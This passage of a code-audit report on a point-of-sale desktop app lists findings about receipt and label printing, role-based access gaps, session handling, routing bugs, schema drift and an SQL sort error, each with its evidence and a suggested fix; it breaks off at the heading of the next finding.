Call `get_printer_status` for the selected printer immediately before `cmd_print_receipt` and refuse the job with a blocking dialog on `paper_out|offline|door_open|paper_jam|error`, and lower its ACL from `owner` so a cashier can actually run the check. Degrade the post-print toast to `Receipt queued to X` unless a status poll confirms the job drained.


### M32. Only the owner can print a label: `cmd_print_raw` is owner-gated, and the failure is swallowed into a message that falsely blames the printer config

- **Where:** `src/barcodes/useLabelBatch.ts:187`
- **Dimension:** print
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> Stocker logs in to label new stock — which is the role the ACL explicitly provisions for it: `commands.toml` grants `record_label_print = "stocker"` and `list_label_prints = "stocker"`, `src/shell/access.ts:9-25` has no entry for `barcodes` so `roleCanAccessShellTarget` defaults it to `stocker`, and the stocker dashboard quick actions are `["items","barcodes"]`. On mount, `usePrintConfig` calls `cmd_get_default_printer` (min_role Cashier) → `Unauthorized`, caught by the `.catch` at usePrintConfig.ts:125, so `defaultPrinterName` stays null. The stocker clicks Print with a TSC label printer set as default and is told **"No default label printer configured — PDF downloaded."** — a statement the app knows to be false. A cashier gets one step further: the name resolves, but `cmd_print_raw` (min_role Owner) rejects the first job, the `Unauthorized` is swallowed into `console.warn`, and they are told **"Direct thermal print unavailable on this platform"** while standing at a Windows machine with a working printer. In practice only the owner can ever print a label, and neither other role is told why.

**Evidence**

```
// src/barcodes/useLabelBatch.ts:179-202
    if (isTauriApp && defaultPrinterName) {
      try {
        ...
        for (const bytes of jobs) await ipc.printRaw(defaultPrinterName, bytes);
        await markPrinted();
        setActionMsg(`Sent ${batch.length} label(s) to ${defaultPrinterName}.`);
        return;
      } catch (rawErr) {
        console.warn("TSPL raw print failed, falling back to PDF:", rawErr);
      }
    }
    await downloadPdf();
    setActionMsg(
```

**Suggested fix**

Set `cmd_print_raw` and `cmd_get_default_printer` to `stocker` in `/commands.toml` (the owner-only gate buys nothing: the bytes go to `WritePrinter` with datatype RAW, never to a shell or a path, and `validate_printer_name` already blocks UNC/traversal). Separately, stop collapsing an `Unauthorized`/device error into the platform-fallback message — surface `extractError(rawErr)` in `actionMsg` instead of `console.warn`.


### M33. ESC/POS receipt writes UTF-8 bytes under code page 437 and pads columns by character count, so any non-ASCII text prints as mojibake and destroys the totals alignment

- **Where:** `src-tauri/src/commands/printing.rs:85`
- **Dimension:** print
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> Owner sets `shop_name` to `श्री पेंट्स` in Settings (free text, no charset restriction anywhere on that path). `center()` sees 11 chars, pads to centre an 11-column string on a 48-column head, then emits 33 UTF-8 bytes; the printer, told `ESC t 0`, renders 33 CP437 glyphs, overruns the line and wraps — the header is two rows of garbage. The same happens per line item: an item named `Asian Paints Royale – Ultra` (en dash U+2013, which Windows autocorrect and pasted supplier catalogues both produce) goes through `two_col` at printing.rs:281 as 27 chars but 29 bytes, so the line total is pushed 2 columns right and, on a 58 mm roll (width 32), wraps onto its own line — the amount column no longer lines up with the `TOTAL` row beneath it. `visible_chars`/`sanitize` truncate by `chars()` too, so `MAX_LINE_LEN` is not a byte bound and a long Devanagari address can emit 3× the intended bytes. The only test in the file (`receipt_starts_with_init_and_ends_with_cut`, printing.rs:547) uses pure-ASCII fixtures, so this never fails in CI.

**Evidence**

```
// printing.rs:70-71 — the printer is switched to CP437
        buf.extend_from_slice(&[ESC, b'@']); // initialize
        buf.extend_from_slice(&[ESC, b't', 0x00]); // ESC t 0 = Code page 437

// printing.rs:83-86 — but raw UTF-8 is written
    fn text(&mut self, s: &str) {
        // Most thermal printers default to code page 437; plain ASCII is safe.
        self.buf.extend_from_slice(s.as_bytes());
    }

// printing.rs:151-156 — sanitize keeps every non-ASCII character
fn sanitize(s: &str, max: usize) -> String {
    s.chars()
        .map(|c| if c.is_control() { ' ' } else { c })
```

**Suggested fix**

Transliterate/fold to the declared code page inside `text()` — map anything outside CP437 to a printable ASCII substitute (`–`→`-`, `₹`→`Rs.`, otherwise `?`) at the point where bytes are appended, so the byte count and the char count are the same number by construction and every column computation in `EscPosBuilder` stays honest. Add a receipt test with a Devanagari shop name and an en-dashed item name asserting each emitted line is ≤ `width` bytes.


### M34. Barcode width is never checked against the label cell, so small stock or multi-column layouts silently print clipped, unscannable labels

- **Where:** `src/pos/tspl.ts:277`
- **Dimension:** print
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> Stocker picks the 25 × 25 mm stock (`THERMAL_SIZES` in src/pos/print.ts:551) at 1 label per row. `cellW = floor(25 * 8 / 1) = 200` dots. A normal SKU barcode `AP-WHT-001` (10 chars) needs `(10+3)*11*2 + 20 = 306` dots ≈ 38 mm. `centerX` cannot centre it, so it returns `xOrigin + SIDE` and the `BARCODE` command is emitted at the left margin; 106+ dots of bars — including the Code128 stop pattern and the right quiet zone — fall off the edge of the label. Every label in the batch is unscannable at the POS counter, and the batch is recorded as printed by `markPrinted()`. The same arithmetic breaks 50 × 25 mm stock the moment the stocker taps the "Labels per row" selector (BulkLabelsPage.tsx:372 offers 1–4): at 2 per row, `cellW = 200` again. Nothing warns — `textOverflows` is wired up once, at BulkLabelsPage.tsx:210, and only for the free-text textarea. `tspl.ts:38` even documents the constraint ("Code128 at narrow=2 ≈ 41mm for 10-char SKU") without enforcing it.

**Evidence**

```
// src/pos/tspl.ts:151-153
export function estimateCode128Dots(barcode: string): number {
  return (barcode.length + 3) * 11 * NARROW + 20;
}

// src/pos/tspl.ts:276-279 — the estimate is used only to centre, never to validate
      if (label.barcode) {
        const barcodeW = estimateCode128Dots(label.barcode);
        const barcodeX = centerX(barcodeW, xOrig, cellW, SIDE);
        out.push(`BARCODE ${barcodeX},${y},"128",${BAR_HEIGHT},0,0,${NARROW},${NARROW},"${esc(label.barcode)}"`);

// src/pos/tspl.ts:64-70 — an over-wide element is pinned to the margin, not rejected
export function centerX(
  elemW: number, xOrigin: number, cellW: number, sidePad: number,
```

**Suggested fix**

Extend the capacity check to the barcode: compute `estimateCode128Dots(row.label.barcode)` per row, compare against `cellW - 2*SIDE`, and block Print with a named message ("AP-WHT-001 needs 38 mm; a 25 mm label at 1 per row gives 22 mm") the way `customOverflows` already blocks free text. Drop `NARROW` to 1 as the automatic retry before refusing — that halves the width and stays scannable at 203 DPI.


### M35. Cashier can read every item's purchase cost through `cmd_list_purchases`/`cmd_get_purchase`, defeating the owner-only `cmd_last_cost` gate and `strip_sensitive_for_role`

- **Where:** `src-tauri/src/commands/purchases.rs:311`
- **Dimension:** rbac
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> A cashier calls `cmd_list_purchases({from_date: null, to_date: null, limit: 100})` (authorize passes, purchases.rs:595). Each returned `Purchase.items[]` carries `unit_price_paise` — the exact per-item purchase cost. `purchase_items.unit_price_paise` is the same column `last_cost_for_item` reads, and `cmd_last_cost` is gated to owner specifically to hide it; `strip_sensitive_for_role` zeroes `Item.cost_paise` for cashier on every items path for the same reason. So the cashier who is denied cost on `get_item`, `list_items`, `cmd_list_items_paged`, and `cmd_last_cost` recovers the full cost sheet — and therefore every margin — for the entire purchase history in one call. `cmd_get_purchase` (purchases.rs:750) and `cmd_list_purchases_paged` (purchases.rs:617) leak the same field.

**Evidence**

```
// commands.toml:138,140,143
cmd_last_cost = "owner"
cmd_list_purchases = "cashier"
cmd_get_purchase = "cashier"

// src-tauri/src/commands/purchases.rs:150-158 — what the OWNER gate protects
pub fn last_cost_for_item(db: &Db, item_id: i64) -> Result<Option<i64>, PurchaseError> {
            "SELECT unit_price_paise FROM purchase_items
             WHERE item_id = ?1
             ORDER BY purchase_id DESC LIMIT 1",

// src-tauri/src/commands/purchases.rs:306-322 — what CASHIER gets back, unfiltered
fn load_items(c: &rusqlite::Connection, purchase_id: i64) -> Result<Vec<PurchaseItem>, rusqlite::Error> {
    let mut stmt = c.prepare(
```

**Suggested fix**

Strip in the same place the items paths do. In `cmd_list_purchases`, `cmd_list_purchases_paged`, `cmd_get_purchase` and `cmd_list_purchases_by_vendor`, resolve the caller's role via `require_auth` and zero `PurchaseItem.unit_price_paise` (and `Purchase.total`, which is the summed cost) for anything below `Role::Owner` — or raise those four commands to `owner` in commands.toml if the inward-history page is owner-only anyway.


### M36. `login_user` never stamps `last_activity`, so a user-switch after a quiet period lands in an immediate session-expiry loop

- **Where:** `src-tauri/src/commands/auth/commands.rs:584`
- **Dimension:** rbac
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> `last_activity` is process-global (`AppState.last_activity`, auth/types.rs:154), not per-session, and only three things write it: `unlock`, `touch_activity`, and a window `Focused(true)` event (ipc_auth.rs:1019). Owner unlocks at 09:00 and last interacts at 09:05; the window stays focused all day, so no focus transition fires. At 09:40 a cashier uses switch-user: `logout_for_switch` (no stamp) then `login_user` (no stamp, and no `authorize` call, so it succeeds). The cashier's very first real command — `cmd_list_sales`, say — reaches `authorize`, sees `last = 09:05`, `now - last = 2100 > 1800`, wipes the freshly-created session and returns `session expired due to inactivity`. Re-logging in reproduces it verbatim, and `touch_activity` cannot break the loop because it is itself behind `authorize` (auth/commands.rs:265) and so destroys the session instead of refreshing it. The app is unusable for that staff member until something causes a window focus transition (alt-tab out and back) — on a kiosk POS, not obvious.

**Evidence**

```
// src-tauri/src/commands/auth/commands.rs:578-591 — login_user installs the session and stops there
    let authenticated_user = User { id, name, role, is_active: true };
    *state.session.lock()...? = Some(authenticated_user.clone());
    *state.failed_attempts.lock()...? = 0;
    clear_lockout(&db_path, &state)?;

    Ok(Session { user: Some(authenticated_user), locked: false })

// src-tauri/src/commands/auth/commands.rs:205-210 — unlock DOES stamp it
    *state.session.lock()...? = Some(user.clone());
    *state.failed_attempts.lock()...? = 0;
    clear_lockout(&db_path, &state)?;
    state
        .last_activity
```

**Suggested fix**

Stamp `state.last_activity.store(now_unix(), Ordering::SeqCst)` in `login_user` right beside the `state.session` write (auth/commands.rs:584), exactly as `unlock` does at :208-210. `first_launch_setup_at_path` and `restore_from_recovery` already stamp (recovery.rs:193, :345), so `login_user` is the lone gap.


### M37. Two registered IPC commands have no ACL row at all, and the RBAC drift test structurally cannot notice because it never looks at the registration list

- **Where:** `src-tauri/src/commands/updater.rs:233`
- **Dimension:** rbac

**Failure scenario**

> Diffing the 206 names in `generate_handler!` against the 207 in commands.toml: `cmd_update_apply` and `cmd_update_pending` are registered with no ACL entry, while `update_apply`, `update_check` and `update_pending` are ACL entries naming no command. The handlers happen to work only because they pass the ghost string to `authorize` rather than their own name. The guarantee the module header claims — "Every command registered in `lib.rs::invoke_handler` must appear in COMMAND_ACL. Commands not in the table are default-denied" (ipc_auth.rs:3-4) — is therefore unenforced, and the three drift tests (`rbac_command_acl_matches_check_acl`, `_no_duplicate_names`, `_valid_roles`) pass green while it is violated. Concretely: deleting the now-meaningless `update_apply` row from commands.toml is a correct-looking cleanup that makes every drift test still pass and turns `cmd_update_apply` into a hard default-deny at runtime — the mandatory auto-update becomes uninstallable, discovered only in production. The same blind spot means a newly registered command whose author forgets `authorize` is caught by nothing in CI.

**Evidence**

```
// src-tauri/src/lib.rs:583-585 — what is REGISTERED
            commands::updater::cmd_update_check,
            commands::updater::cmd_update_apply,
            commands::updater::cmd_update_pending,

// commands.toml:217-220 — what the ACL lists (two of these name no command)
cmd_update_check = "stocker"
update_check = "stocker"
update_apply = "stocker"
update_pending = "stocker"

// src-tauri/src/commands/updater.rs:232-247 — the handlers guard under the ghost names
pub async fn cmd_update_apply(app: AppHandle, state: tauri::State<'_, AppState>) -> Result<(), AppError> {
    ipc_auth::authorize("update_apply", state.inner())?;
```

**Suggested fix**

Have build.rs also parse the `generate_handler![...]` list out of lib.rs (or emit it from a macro) and add a fourth test asserting registration-set == commands.toml key-set. Then rename the three handler guard strings to match their command names (`cmd_update_check`/`cmd_update_apply`/`cmd_update_pending`) and delete the three ghost rows.


### M38. build.rs generates a TypeScript ACL that nothing imports; the frontend runs on a hand-copied 209-entry mirror that is consulted for only three keys and has already drifted

- **Where:** `src/lib/security/acl.ts:28`
- **Dimension:** rbac
- **Corroborated:** DUP-ACL — rbac + arch found the same ACL triplication

**Failure scenario**

> `canInvoke`/`minRole` from `acl.generated.ts` are referenced nowhere outside that generated file, so the build-time codegen ships dead code. `canDo` — the hand-written path — has exactly five call sites in `src/`, and all five pass one of the three frontend-only pseudo-ops (`create_vendor_payment` at VendorList.tsx:105, `archive_item` at ItemList.tsx:429/621, `import_items` at ItemList.tsx:600). The other 206 entries in `OPS` are never read. Drift has therefore already occurred unnoticed: `cmd_count_active_cashiers` (commands.toml:151, cashier) is absent from `OPS` entirely, so `canDo(role, "cmd_count_active_cashiers")` returns false for every role including owner — if any future UI gates on it, the feature is invisible to everyone and the cause (`RANK[undefined]` → NaN → false) is silent. Real frontend gating meanwhile lives in two unrelated places with a third hierarchy table: `RoleGuard` (`roleGuard.tsx:4-8`, its own `ROLE_HIERARCHY` with different numbers) and per-component role literals such as `ItemList.tsx:100 const canEdit = role === "owner" || role === "stocker";`. Four role tables, one generated and unused, one hand-copied and 98% unread.

**Evidence**

```
// src-tauri/build.rs:67-68 — the generated artifact
    let ts_path = Path::new(repo_root).join("src/lib/security/acl.generated.ts");
    std::fs::write(&ts_path, &ts).unwrap();

// src/lib/security/acl.ts:1-2, 20-28 — the hand-maintained rival it was meant to replace
/**
 * Mirror of src-tauri/src/security/ipc_auth.rs. Update both in lockstep when ACL changes.
...
 * Source of truth: `COMMAND_ACL` in `ipc_auth.rs` (lines 75–933).
 */
export const OPS: Record<string, Role> = {

// src/lib/security/acl.ts:321-326 — the only consumer
export function canDo(role: Role | null | undefined, op: string): boolean {
```

**Suggested fix**

Delete `src/lib/security/acl.ts`'s 206 duplicated command rows and re-point `canDo` at the generated `ACL`/`canInvoke` from `acl.generated.ts`, keeping only the three frontend-only pseudo-ops in a small separate map. Drop the `generate_rbac` TS emission entirely if it stays unused. That collapses the drift surface to one generated table plus `RoleGuard`.


### M39. Unsaved-changes guard traps the user in a loop on any same-tab navigation, because executeNav never updates the sub-route

- **Where:** `src/App.tsx:435`
- **Dimension:** react
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> `salesRoute`/`inwardRoute`/`formulasRoute` are derived from the hash but stored in `useState` and written on exactly one code path: the non-dirty branch of `onHash`. `executeNav` — the only thing the guard modal calls — sets `tab` and the hash but not the sub-route. Concretely: cashier is on `#/sales/new` with items in the cart, so `isAnyFormDirty()` is true. They click a bill in the page's own "Recent bills" list (SalesPage.tsx:716, `setHash(`#/sales/${s.id}`)`). `onHash` fires, sees dirty, reverts the hash to `#/sales/new` and opens the guard modal with `pendingNav = { tab: "sales", hash: "#/sales/42" }`. The user clicks Discard. `executeNav("sales", "#/sales/42")` runs: `setTab("sales")` is a no-op (already "sales") and `salesRoute` stays "new", so SalesPage never unmounts and its `useDirtyForm` never decrements the module counter. The `setHash` fires another hashchange, `isAnyFormDirty()` is still true, and the guard reverts and re-opens the modal. The loop repeats on every Discard press — the cashier cannot leave the page except by pressing Cancel or manually emptying the cart. The same trap hits `#/inward/new` → `#/inward/42`. It is worse in edit mode: `useSaleDraft.ts:132` (`if (!draftLoading && draftData.lines.length > 0) markDirty();`) marks the form dirty as soon as an existing sale finishes hydrating, so opening `#/sales/edit/42` and clicking any recent bill loops without the user having typed anything. Cross-tab navigation happens to escape only because `setTab` changes there and unmounts the dirty page before the queued hashchange runs.

**Evidence**

```
  function executeNav(t: AppShellTab, hash?: string) {
    setTab(t);
    setHash(hash ?? (t === "dashboard" ? "#/" : `#/${t}`));
  }

(the only writer of the sub-route state, lines 340-356:)
    const onHash = () => {
      if (suppressing) { suppressing = false; return; }
      if (isAnyFormDirty()) {
        const targetHash = window.location.hash;
        const targetTab = readTab();
        suppressing = true;
        setHash(prevHash.current);
        setPendingNav({ tab: targetTab, hash: targetHash });
```

**Suggested fix**

Have `executeNav` recompute all four route states from the target hash (`setTab`, `setSalesRoute(readSalesSubRoute())`, etc.) after setting the hash, or reset the dirty flag before navigating — routing state derived from the hash should have a single update function both paths call.


### M40. The app-level unsaved-changes modal's "Save draft" and "Discard" buttons run byte-identical code — Discard discards nothing

- **Where:** `src/App.tsx:971`
- **Dimension:** react

**Failure scenario**

> The two handlers are textually identical: neither deletes the draft row nor clears the cart. Concretely: cashier builds a ₹3,200 cart on `#/sales/new`, decides it was the wrong customer, clicks the sidebar to leave, and picks "Discard" expecting the cart to be thrown away. Instead `executeNav` just navigates; the `sale` draft row written by `useAutosave` stays in the DB and the cart state stays in the still-mounted or remounted page. The next person on the sales list sees the "Draft · Open (n items)" chip (SalesListPage.tsx:346-351) offering the abandoned cart back — the very cart the user said to discard. SalesPage's own modal does distinguish the two (`handleDiscardAndExit` at SalesPage.tsx:331 calls `void deleteDraft(`sale-${kind}`)`), so the app-level one is silently weaker than the page-level one users see elsewhere.

**Evidence**

```
        onSaveDraft={() => {
          const nav = pendingNav;
          const shouldQuit = pendingQuit;
          setShowNavGuard(false);
          setPendingNav(null);
          setPendingQuit(false);
          if (shouldQuit) void getCurrentWindow().close();
          if (nav) executeNav(nav.tab, nav.hash);
        }}
        onDiscard={() => {
          const nav = pendingNav;
          const shouldQuit = pendingQuit;
          setShowNavGuard(false);
          setPendingNav(null);
```

**Suggested fix**

Make `onDiscard` delete the active draft before navigating (route it through the page's discard path, or call `deleteDraft` for the pending form's key), or drop the third button so the modal stops offering a choice it does not honor.


### M41. Escape anywhere on the sales page wipes the entire cart and the selected customer with no confirmation

- **Where:** `src/pos/sales/SalesPage.tsx:110`
- **Dimension:** react

**Failure scenario**

> `useFormShortcuts` binds Escape at page scope with `preventDefault: false` (src/lib/shortcuts/useFormShortcuts.ts:28-34) and `onCancel` here is `clearDraft` → `draft.resetCart()`, which sets customer to null, walkIn true, lines to [], billDiscount 0, splits [] and ackFlag false (useSaleDraft.ts:305-312). `useShortcut` skips the handler only when focus is inside an INPUT/TEXTAREA/SELECT (src/lib/shortcuts.ts:52, `isTypingTarget`). Concretely: cashier has a 12-line cart for a named customer, clicks the "Bill / FBill / Quotation" segmented control or the Save button (focus is now on a `<button>`, not a typing target), then presses Escape out of habit — to dismiss a toast, close the scan dropdown after it has already lost focus, or just reflexively. The whole cart and customer vanish instantly with no dialog, no toast and no undo; the customer has to be re-selected and all 12 lines re-scanned. Escape on every other surface in this app is a dismiss gesture (ItemSearchInput.tsx:524 closes the dropdown, DataList.tsx:364 clears the search), so nothing trains the user to expect destruction here.

**Evidence**

```
  const clearDraft = useCallback(() => {
    draft.resetCart();
    setError(null);
  }, [draft.resetCart]);

  useFormShortcuts({
    onSubmit: () => handleSubmit({ preventDefault: () => {} } as FormEvent),
    onCancel: clearDraft,
    submitOnEnter: false,
  });
```

**Suggested fix**

Require a confirmation for Escape when `lines.length > 0` — reuse the existing `UnsavedChangesModal` (set `pendingExit` and `showExitModal`) instead of calling `resetCart()` directly, or restrict `onCancel` to clearing `error` only.


### M42. src/pos/hooks/useCart.ts is a dead 280-line third implementation of the cart money math

- **Where:** `src/pos/hooks/useCart.ts:98`
- **Dimension:** react

**Failure scenario**

> `grep -rn "useCart" src/ tests/` returns no hits outside the file itself — nothing imports it, and it is not re-exported from `src/pos/hooks/index.ts` (which exports only `useDirtyForm`, `isAnyFormDirty`, `useAutosave`, `PageBadgeCtx`, `usePageBadge`). Meanwhile `useSaleDraft` and `useInwardDraft` each re-implement the same state machine, and the repo's own rule is that the money mirror "lives in `src/lib/cartMath.ts` and is composed here, never reimplemented" (useSaleDraft.ts:4-5). This file violates that rule with its own inline `Math.round(l.qty * l.price)` subtotal and `Math.max(0, ...)` total, and it also carries an unused-import tail (`saveDraft, getDraft, deleteDraft` at line 6 and `toast`/`extractError` at lines 7-8 are never referenced in the file). The drift has already happened: a reviewer or agent reading `src/pos/hooks/` for "the cart hook" lands on the authoritative-looking one that nothing runs, and any money fix applied here silently ships nothing. Its `total` also differs from the live path — it subtracts `lineDiscountTotal` from a subtotal that `cartMath` already nets, so porting it back would double-count line discounts.

**Evidence**

```
function computeSubtotal<TLine extends CartLine>(lines: TLine[]): number {
  return lines.reduce((s, l) => s + Math.round(l.qty * l.price), 0);
}
...
  const total = useMemo(() => Math.max(0, subtotal - lineDiscountTotal - billDiscount), [subtotal, lineDiscountTotal, billDiscount]);
```

**Suggested fix**

Delete `src/pos/hooks/useCart.ts`. If the abstraction is wanted later, rebuild it on top of `cartMath` with `useSaleDraft`/`useInwardDraft` as its only two callers.


### M43. A role downgrade on the shared machine leaves the whole content area blank — RoleGuard has no fallback and the tab/hash survive lock+unlock

- **Where:** `src/App.tsx:708`
- **Dimension:** routing
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> Owner is on #/reports/sales (tab state = "sales-report"). Idle 15 minutes -> the timer at App.tsx:371-376 calls lock() and setPhase("locked"). App.tsx:456 returns the LockScreen from inside the same App component, so the `tab` useState (App.tsx:226) is NOT reset. A stocker then unlocks with their own PIN — lockScreen.tsx:95-101 calls loginUser(name, pin), setSession(newSession), setPhase("unlocked") and never touches the hash. App re-renders with tab still "sales-report" and role "stocker", so `RoleGuard minRole="owner"` hits the `fallback = null` default and renders nothing. The stocker sees the app chrome with a completely empty content region: no "you don't have access" message, no redirect to the dashboard, and no sidebar item highlighted (AppShell filters the nav by role, so "Reports" isn't even there to click away from). The only escape is guessing that a sidebar item will fix it. Same blank outcome for owner->cashier on #/settings, #/logs, #/health, #/day-close, and for cashier->stocker on #/sales, #/inward, #/customers, #/vendors.

**Evidence**

```
// App.tsx:707-728 (same shape at 554, 664, 730, 786, 803, 820, 831, 842)
      {tab === "sales-report" && (
        <RoleGuard minRole="owner">

// src/lib/security/roleGuard.tsx:16-23
export function RoleGuard({ minRole, children, fallback = null }: RoleGuardProps) {
  const currentRole = useSecurity((s) => s.session.user?.role);
  const currentLevel = currentRole ? (ROLE_HIERARCHY[currentRole] ?? -1) : -1;
  const requiredLevel = ROLE_HIERARCHY[minRole] ?? -1;
  if (currentLevel >= requiredLevel) return <>{children}</>;
  return <>{fallback}</>;
}

// App.tsx:407-413 — lockNow never touches the hash or tab state
```

**Suggested fix**

Either give every RoleGuard in App.tsx an explicit fallback (an EmptyState saying the role lacks access), or — better, one place — add an effect in App.tsx that runs on `session.user?.role` change and, when `!roleCanAccessShellTarget(role, tab)` (src/shell/access.ts:27 already exists for exactly this), calls setHash("#/") + setTab("dashboard"). The nav-level filter and the route-level guard should read from the same access.ts table.


### M44. src/shell/router.tsx and its two hooks are dead code, and the only routing test exercises that dead copy — the live readSalesSubRoute has zero coverage

- **Where:** `tests/frontend/routing.test.ts:7`
- **Dimension:** routing
- **Corroborated:** DUP-ROUTEDUP — routing + arch found the duplicated router

**Failure scenario**

> `grep -rn "useTabRouting" src` matches only src/shell/hooks/useTabRouting.ts itself — nothing imports it. useTabRouting is the sole consumer of useNavGuard, and those two are the sole importers of ../router. App.tsx instead carries byte-identical private copies of HASH_REDIRECTS, restoreLastHash, readTab, readSalesSubRoute, readFormulasSubRoute, readInwardSubRoute, applyHashRedirect and RouteFallback at lines 124-214 (I diffed App.tsx:137-214 against router.tsx:5-81: the only differences are the `export` keywords and the extra `restoreLastHash()` call — they have not drifted yet, but nothing prevents it). The consequence today is that routing.test.ts, the repository's only routing test, asserts against a file the application never loads: every fix to App.tsx's live readSalesSubRoute ships untested, and every fix to router.tsx ships to nobody. The test's own stale message ("not found in App.tsx") records that the file it reads was already swapped out from under it once. Its RET-001-... case documents a return-id format that, if it ever were produced, would hit the `(\d+)` matcher at App.tsx:592, fall to the id=0 sentinel, and render "Return #0 not found."

**Evidence**

```
// tests/frontend/routing.test.ts:7-9 — reads the dead file, error text still names the live one
const app = readFileSync("src/shell/router.tsx", "utf8");
const fnStart = app.indexOf("function readSalesSubRoute");
if (fnStart < 0) throw new Error("readSalesSubRoute not found in App.tsx");

// tests/frontend/routing.test.ts:26 — asserts an id format the LIVE renderer cannot parse
  { url: "#/sales/return/RET-001-2025-06-24-001", expect: "return-detail" },

// App.tsx:591-593 — what actually renders for a return-detail route
      {tab === "sales" && salesRoute === "return-detail" ? (() => {
        const match = window.location.hash.match(/^#\/sales\/return\/(\d+)$/);
        const id = match ? Number(match[1]) : 0;
```

**Suggested fix**

Delete src/shell/router.tsx, src/shell/hooks/useTabRouting.ts and src/shell/hooks/useNavGuard.tsx, then export readTab/readSalesSubRoute/readInwardSubRoute/readFormulasSubRoute from App.tsx (or a new src/shell/routing.ts that App.tsx imports) and repoint tests/frontend/routing.test.ts at that single source. Drop the RET-001 case or make the renderer accept it.


### M45. schema_final.sql is not the final schema: every fresh install still runs M-INLINE-021 and M-INLINE-022, so the shipped file's own contract is false and the only schema validator checks a file the DB never actually has

- **Where:** `src-tauri/src/db/schema_final.sql:706`
- **Dimension:** schema

**Failure scenario**

> scripts/check-sql-schema.cjs:10-17 validates only `schema_final.sql`, so the six schema objects the app actually depends on at runtime (day_close.cash_in_paise / cash_out_paise, read and written at commands/day_close.rs:380, 460, 553, 630, plus the four day-close v2 tables) are never validated by CI at all. Anyone reading schema_final.sql to answer "what does day_close look like?" gets the wrong answer — which is precisely how the M-INLINE-027 `SELECT *` defect above was introduced: that DDL was written from schema_final.sql's 16-column day_close while the live table already had 18. The drift is self-propagating.

**Evidence**

```
mod.rs:7-10 states the contract:
/// Canonical final schema for a fresh database — absorbs every table, index,
/// and seed row from schema.sql plus migrations 001–009 so that a new DB
/// needs zero migrations.
pub(crate) const SCHEMA_FINAL: &str = include_str!("schema_final.sql");

But schema_final.sql:706-724 `CREATE TABLE day_close (...)` ends at `updated_by` with no cash_in_paise / cash_out_paise, and the file contains no cash_movement_categories / day_close_v2 / day_close_lines / day_close_audit.

Applying the file verbatim to sqlite3 confirms it:
  PRAGMA table_info(day_close) -> 17 rows, last is `16|updated_by`; no cash_in_paise, no cash_out_paise.
  SELECT name FROM sqlite_master WHERE type='table' -> no day_close_v2, day_close_lines, day_close_audit, cash_movement_categories.

So mod.rs:806-822 (two ALTERs) and mod.rs:829-928 (four CREATEs) fire on literally every new installation.
```

**Suggested fix**

Fold the M-INLINE-021 columns and the M-INLINE-022 tables into schema_final.sql, leaving the migrations as no-op-guarded catch-ups for old installs; then the file matches what a fresh DB really has and check-sql-schema.cjs validates the real shape.


### M46. schema.sql / schema_v1.sql / schema_v2.sql / schema_v4.sql ship inside src/db but nothing reads them, and the build docs still name schema.sql as the canonical source

- **Where:** `src-tauri/src/db/schema.sql:1`
- **Dimension:** schema

**Failure scenario**

> A drift check that validates Rust column references against `schema.sql` passes or fails on a schema no installed database has had since the hard cutover: a column present in schema.sql but absent from schema_final.sql + the inline chain reads as clean and then throws `no such column` at the shop, and a column added correctly to schema_final.sql reads as drift. The same trap catches any human: the task brief handed to this audit described schema.sql as "Live schema", which is exactly the misread the file's presence invites. (I could not locate the `--sql` checker's implementation in the tree, so the doc may describe a tool that no longer exists — which is its own drift.)

**Evidence**

```
The only schema the binary embeds is mod.rs:10:
pub(crate) const SCHEMA_FINAL: &str = include_str!("schema_final.sql");

`grep -rn "include_str" src-tauri/src/` returns that one line and nothing else. schema.sql (811 lines), schema_v1.sql (305), schema_v2.sql (29) and schema_v4.sql (60) sit next to it, compiled into nothing.

But docs/build/drift-check.md:26 still describes the SQL drift check as:
| `--sql` | Parses Rust SQL string literals, extracts column refs … checks each col exists in canonical `schema.sql` | …

and src-tauri/src/db/migrations.rs:44-48 records that the old path is already abandoned:
    /// Fresh DBs bypass the migration chain entirely (see `Db::is_fresh_database`
    /// and `SCHEMA_FINAL` in `db/mod.rs`), so this test validates the fresh-DB
    /// path rather than the old `schema.sql` → 009 chain (which has a pre-existing
    /// bug in M009 that references `notes` before it was added).
```

**Suggested fix**

Move schema.sql / schema_v1 / schema_v2 / schema_v4 into docs/schema-archive/ alongside the other legacy SQL, and point docs/build/drift-check.md at schema_final.sql.


### M47. Formulas list hard-errors when sorted by "sales_count" or "last_sold_at" — ORDER BY qualifies a SELECT alias with the table name

- **Where:** `src-tauri/src/commands/formulas.rs:505`
- **Dimension:** sql
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> `sales_count` and `last_sold_at` are aliases in the SELECT list, not columns of `formulas`. SQLite resolves a table-qualified ORDER BY term (`f.sales_count`) against the table only, never against the result alias. `sanitize_sort` whitelists both names, so they reach the `format!` unchanged and the statement fails to prepare. I reproduced this against a replica of the exact SELECT: `Parse error: no such column: f.sales_count` and `no such column: f.last_sold_at`. The chain is live end to end — `src/domain/formulas/FormulasPage.tsx:144-145` declares `sortField: "sales_count", sortable: true` and `:156-157` declares `sortField: "last_sold_at", sortable: true`, and `src/lib/query/createServerSource.ts:46` forwards it as `sort_field`. Concretely: a stocker opens Formulas and clicks the "Sales" column header -> `cmd_list_formulas_paged` returns a rusqlite prepare error -> the list renders an error state with zero rows. Same for the "Last sold" header. Both columns are permanently unusable. The `id_code ASC` special case at :502 is the only reason the default view works.

**Evidence**

```
const FORMULAS_SORT_WHITELIST: &[&str] =
    &["id_code", "name", "is_active", "sales_count", "last_sold_at"];   // :466-467

// :501-508
let order_by = if sort_field == "id_code" && sort_dir == "ASC" {
    " ORDER BY f.is_active DESC, f.id_code ASC LIMIT ? OFFSET ?".to_string()
} else {
    format!(
        " ORDER BY f.{} {} LIMIT ? OFFSET ?",
        sort_field, sort_dir
    )
};

// :516-520 -- sales_count / last_sold_at are SELECT-list aliases, not columns of `formulas`
```

**Suggested fix**

Drop the `f.` qualifier for the two computed columns: `let sort_col = match sort_field.as_str() { "sales_count" | "last_sold_at" => sort_field.clone(), other => format!("f.{other}") };` and interpolate `sort_col`. This is the pattern `commands/sales/list.rs:61-64` already uses for `customer_name`.


### M48. Low-stock alerts are never resolved for multi-location items — the resolve query compares per-location qty while the detect query compares SUM

